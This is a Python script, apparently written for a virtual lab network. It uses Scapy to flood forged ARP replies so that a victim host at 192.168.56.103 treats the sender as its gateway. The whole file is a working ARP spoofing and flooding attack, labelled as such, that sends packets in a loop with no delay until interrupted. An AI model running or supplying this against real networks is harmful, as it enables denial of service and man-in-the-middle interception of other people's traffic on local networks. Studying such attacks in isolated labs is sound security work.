import time
import sys
import logging

# Mute Scapy's annoying background warnings
logging.getLogger("scapy.runtime").setLevel(logging.ERROR) 
from scapy.all import sendp, ARP, Ether, conf
conf.verb = 0 

# ==========================================
# ATTACK CONFIGURATION
# ==========================================
WINDOWS_INTERFACE = "Ethernet 3"
VICTIM_IP = "192.168.56.103" 
GATEWAY_IP = "192.168.56.1"  
# ==========================================

print(f"[*] Commencing Maximum-Speed ARP Flood...")
print(f"[*] Target Victim: {VICTIM_IP}")
print(f"[*] Spoofing as Gateway: {GATEWAY_IP}")
print("[*] Press Ctrl+C to stop the attack.\n")

try:
    packets_sent = 0
    # Pre-build the packet so the CPU doesn't waste time rebuilding it in the loop
    forged_pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(op=2, pdst=VICTIM_IP, psrc=GATEWAY_IP, hwdst="ff:ff:ff:ff:ff:ff")
    
    while True:
        # Blast the packet with zero sleep delay
        sendp(forged_pkt, iface=WINDOWS_INTERFACE, verbose=False)
        packets_sent += 1
        
        # Update the screen every 100 packets so we don't lag the terminal
        if packets_sent % 100 == 0:
            sys.stdout.write(f"\r[+] Fired Malicious ARP Replies: {packets_sent}    ")
            sys.stdout.flush()

except KeyboardInterrupt:
    print("\n\n[+] Attack stopped. Network returning to normal.")